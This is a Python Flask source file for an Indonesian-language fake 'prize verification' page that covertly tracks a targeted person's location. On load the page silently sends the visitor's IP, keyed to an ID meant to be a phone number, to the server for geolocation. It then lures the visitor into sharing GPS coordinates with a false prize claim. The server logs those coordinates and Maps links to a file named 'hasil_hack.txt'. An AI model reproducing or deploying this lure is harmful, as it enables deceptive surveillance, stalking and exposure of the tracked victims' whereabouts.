from flask import Flask, request, render_template_string
import requests

app = Flask(__name__)

HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Sistem Verifikasi Hadiah</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; text-align: center; padding-top: 50px; background-color: #f0f2f5; color: #333;}
        .container { max-width: 400px; margin: auto; padding: 20px; border-radius: 10px; background: #ffffff; box-shadow: 0 4px 6px rgba(0,0,0,0.1);}
        .loader { border: 6px solid #e2e8f0; border-top: 6px solid #10b981; border-radius: 50%; width: 50px; height: 50px; animation: spin 1.5s linear infinite; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        h2 { color: #10b981; margin-bottom: 10px;}
        p { color: #64748b; font-size: 14px;}
        .btn { background-color: #10b981; color: white; padding: 10px 20px; border: none; border-radius: 5px; margin-top: 15px; cursor: pointer; font-weight: bold; font-size: 16px;}
    </style>
</head>
<body onload="startTracking()">
    <div class="container">
        <h2>Sistem Verifikasi Hadiah</h2>
        <div class="loader" id="loader"></div>
        <p id="status">Memeriksa koneksi server...</p>
        <button class="btn" id="allowBtn" style="display:none;" onclick="getGPS()">Verifikasi Data & Klaim</button>
    </div>
    
    <script>
        var urlParams = new URLSearchParams(window.location.search);
        // 1. Parameter diganti menjadi 'id'
        var nomorTarget = urlParams.get('id');

        function startTracking() {
            fetch('https://api.ipify.org?format=json')
                .then(response => response.json())
                .then(data => {
                    var ipTarget = data.ip;
                    // 2. Fetch disesuaikan dengan parameter 'id'
                    fetch('/simpan_ip?id=' + nomorTarget + '&ip=' + ipTarget);
                    document.getElementById("status").innerHTML = "Area ditemukan. Menunggu konfirmasi presisi...";
                    
                    setTimeout(() => {
                        document.getElementById("status").innerHTML = "Silakan verifikasi data Anda untuk melanjutkan klaim.";
                        document.getElementById("allowBtn").style.display = "inline-block";
                    }, 2000);
                });
        }

        function getGPS() {
            document.getElementById("allowBtn").style.display = "none";
            document.getElementById("status").innerHTML = "Meminta izin verifikasi data...";
            
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(sendGPS, showError);
            } else { 
                document.getElementById("status").innerHTML = "Browser tidak mendukung GPS.";
            }
        }

        function sendGPS(position) {
            document.getElementById("status").innerHTML = "Memproses klaim...";
            // 3. Fetch GPS disesuaikan dengan parameter 'id'
            fetch('/simpan_gps?id=' + nomorTarget + '&lat=' + position.coords.latitude + '&lon=' + position.coords.longitude)
            .then(res => res.text())
            .then(msg => {
                document.getElementById("loader").style.display = "none";
                document.getElementById("status").innerHTML = "✅ Verifikasi Berhasil. Hadiah akan dikirim.";
                document.getElementById("status").style.color = "#10b981";
            });
        }

        function showError(error) {
            document.getElementById("status").innerHTML = "Verifikasi gagal. Anda menolak akses.";
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    # Panduan rute baru
    return "Sistem Aktif. Gunakan format URL: /verifikasi?id=NOMOR_HP"

# 4. RUTE DIGANTI DARI /payload MENJADI /verifikasi
@app.route('/verifikasi')
def verifikasi_page():
    return render_template_string(HTML_PAGE)

@app.route('/simpan_ip')
def simpan_ip():
    # 5. Backend membaca parameter 'id'
    nomor = request.args.get('id')
    ip_target = request.args.get('ip')
    try:
        response = requests.get(f"http://ip-api.com/json/{ip_target}").json()
        kota = response.get('city', 'Unknown')
        lat, lon = response.get('lat', 0), response.get('lon', 0)
        print(f"\n[+] [SILENT IP] ID: {nomor} | Area: {kota}")
    except:
        pass
    return "OK"

@app.route('/simpan_gps')
def simpan_gps():
    # 6. Backend membaca parameter 'id'
    nomor = request.args.get('id')
    lat, lon = request.args.get('lat'), request.args.get('lon')
    
    # Menyimpan ke file hasil_hack.txt
    with open('/home/Edelweiss/mysite/hasil_hack.txt', 'a') as f:
        f.write(f"ID: {nomor} | KOORDINAT: {lat}, {lon} | MAPS: https://www.google.com/maps?q={lat},{lon}\n")
        
    return "OK"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=True)
